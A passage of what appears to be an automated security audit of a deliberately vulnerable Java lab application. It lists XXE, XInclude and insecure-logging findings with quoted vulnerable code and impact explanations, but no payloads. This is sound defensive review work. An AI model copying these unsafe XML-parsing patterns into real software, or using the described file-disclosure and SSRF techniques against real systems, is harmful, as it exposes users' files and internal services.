              dbf.setNamespaceAware(true);  // 支持XInclude
              dbf.setFeature("http://apache.org/xml/features/disallow-doctype-decl", true);
              dbf.setFeature("http://xml.org/sax/features/external-general-entities", false);
              dbf.setFeature("http://xml.org/sax/features/external-parameter-entities", false);
  
              DocumentBuilder db = dbf.newDocumentBuilder();
              StringReader sr = new StringReader(body);
              InputSource is = new InputSource(sr);
              Document document = db.parse(is);  // parse xml
```
- **Explanation**: The `/xxe/DocumentBuilder/xinclude/sec` endpoint disables DOCTYPE-based XXE, but it still enables XInclude on user-controlled XML. An attacker can submit an `xi:include` element pointing to local files or internal/external URLs, causing file inclusion or SSRF. Impact is somewhat limited because the included content is only logged rather than returned, but the parser still performs the unsafe external inclusion.

### [HIGH] XXE via SAXParserFactory-derived XMLReader
- **File**: `src/main/java/org/joychou/controller/XXE.java:351`
- **CWE**: CWE-611
- **Evidence**:
```
SAXParserFactory spf = SAXParserFactory.newInstance();
              SAXParser saxParser = spf.newSAXParser();
              XMLReader xmlReader = saxParser.getXMLReader();
              xmlReader.parse(new InputSource(new StringReader(body)));
```
- **Explanation**: The `/xxe/XMLReader/vuln` endpoint obtains an `XMLReader` from a `SAXParserFactory` without applying secure XML features. Parsing untrusted XML allows external entity resolution, enabling file disclosure, SSRF, or DoS.

### [HIGH] XXE via dom4j DocumentHelper.parseText
- **File**: `src/main/java/org/joych

## src/main/java/org/joychou/controller/othervulns/ooxmlXXE.java



### HIGH XXE in Apache POI XLSX parsing
- **File**: `src/main/java/org/joychou/controller/othervulns/ooxmlXXE.java:46`
- **CWE**: CWE-611
- **Evidence**:
```
XSSFWorkbook wb = new XSSFWorkbook(file.getInputStream()); // xxe vuln
```
- **Explanation**: The endpoint accepts an untrusted `MultipartFile` and passes its stream directly to `XSSFWorkbook`. In vulnerable Apache POI versions (as indicated by the class comment, <3.15), the underlying XML parser does not disable external entity resolution. An attacker can upload a crafted `.xlsx` containing XML parts with external entity declarations to read local files, perform SSRF against internal services, or cause denial of service via entity expansion.

## src/main/java/org/joychou/controller/othervulns/xlsxStreamerXXE.java



### HIGH XXE in xlsx-streamer XML parsing
- **File**: `src/main/java/org/joychou/controller/othervulns/xlsxStreamerXXE.java:36`
- **CWE**: CWE-611
- **Evidence**:
```
StreamingReader.builder().open(file.getInputStream());
```
- **Explanation**: The endpoint accepts an uploaded file and passes its input stream directly to `StreamingReader`. XLSX files are ZIP archives containing XML files such as `xl/workbook.xml`. In vulnerable versions of `xlsx-streamer` below 2.1.0, the underlying XML parsing does not disable external entities or DTDs. An attacker can upload a crafted XLSX file containing an external entity in `xl/workbook.xml` to read local files, perform SSRF against internal services, or cause denial of service.

## src/main/java/org/joychou/security/WebSecurityConfig.java



## src/main/resources/logback-online.xml



### MEDIUM Insecure configuration: Logback JMXConfigurator enabled
- **File**: `src/main/resources/logback-online.xml:11`
- **CWE**: CWE-284
- **Evidence**:
```
<jmxConfigurator/>
```
- **Explanation**: This enables Logback’s JMX configurator, which registers JMX MBeans that allow runtime modification of logging configuration. If the application’s JMX interface is reachable by untrusted users or processes, an attacker can alter logger levels, appenders, or logging patterns to hide malicious activity, cause log tampering, trigger excessive logging, or contribute to denial of service. In production configurations, this feature should be disabled unless explicitly required, and JMX access should be protected with strong authentication and authorization.
